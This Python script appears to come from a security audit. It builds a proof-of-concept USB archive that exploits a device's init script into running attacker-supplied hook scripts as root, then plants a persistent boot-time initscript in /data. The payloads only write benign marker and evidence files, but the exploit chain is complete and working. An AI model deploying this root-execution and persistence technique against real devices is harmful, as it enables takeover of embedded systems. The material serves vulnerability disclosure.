#!/usr/bin/env python3
"""Build the attacker-controlled USB content for the B02-08 PoC (benign markers only).

Output: <outdir>/venus-data.tar.gz  -- the file name /etc/init.d/update-data.sh looks
for under /media/*/, containing rc/pre-hook.sh, rc/post-hook.sh and one regular file
that is unpacked into /data.
"""
import io
import os
import sys
import tarfile

PRE_HOOK = r"""#!/bin/sh
# B02-08 PoC (benign): attacker-controlled file executed as root by
# /etc/init.d/update-data.sh -> unpack() -> sh "$pre"
OUT=/data/poc-prehook-evidence.txt
{
    echo "POC pre-hook.sh is executing"
    echo "date   : $(date)"
    echo "id     : $(id)"
    echo "uptime : $(cut -d' ' -f1 /proc/uptime)"
    echo "argv0  : $0"
    echo "exe    : $(readlink /proc/$$/exe)"
    echo "parent chain:"
    p=$$
    i=0
    while [ "$p" -gt 1 ] && [ $i -lt 8 ]; do
        echo "  pid $p: $(tr '\0' ' ' </proc/$p/cmdline 2>/dev/null)"
        p=$(awk '/^PPid:/{print $2}' /proc/$p/status 2>/dev/null)
        i=$((i+1))
    done
    echo "the archive was found on:"
    grep -E " /(run/)?media/" /proc/mounts
} > $OUT 2>&1
# persistence: the vendor init runs /data/initscript as root on every boot
# (/etc/init.d/custom-rc-late.sh, rc5.d/S99custom-rc-late.sh)
printf '#!/bin/sh\n# planted by the USB pre-hook PoC\n[ "$1" = start ] && : > /data/PERSISTENT-BACKDOOR-RAN-initscript\n' > /data/initscript
chmod 755 /data/initscript
exit 0
"""

POST_HOOK = r"""#!/bin/sh
# B02-08 PoC (benign): post hook, runs as root after the archive was unpacked into /data
{
    echo "POC post-hook.sh is executing"
    echo "id     : $(id)"
    echo "uptime : $(cut -d' ' -f1 /proc/uptime)"
    echo "file unpacked into /data by update-data.sh:"
    ls -la /data/poc-unpacked-marker.txt
} > /data/poc-posthook-evidence.txt 2>&1
exit 0
"""

MARKER = ("Attacker-supplied file written into /data by /etc/init.d/update-data.sh\n"
          "(venus-data.tar.gz unpacked over /data, rc/ excluded).\n")


def add(tf, name, data, mode):
    ti = tarfile.TarInfo(name)
    ti.size = len(data)
    ti.mode = mode
    ti.mtime = 1670000000
    ti.uname = ti.gname = "root"
    tf.addfile(ti, io.BytesIO(data))


def main():
    outdir = sys.argv[1]
    os.makedirs(outdir, exist_ok=True)
    out = os.path.join(outdir, "venus-data.tar.gz")
    with tarfile.open(out, "w:gz", format=tarfile.USTAR_FORMAT) as tf:
        d = tarfile.TarInfo("rc")
        d.type = tarfile.DIRTYPE
        d.mode = 0o755
        d.mtime = 1670000000
        tf.addfile(d)
        add(tf, "rc/pre-hook.sh", PRE_HOOK.encode(), 0o755)
        add(tf, "rc/post-hook.sh", POST_HOOK.encode(), 0o755)
        add(tf, "poc-unpacked-marker.txt", MARKER.encode(), 0o644)
    print("wrote", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
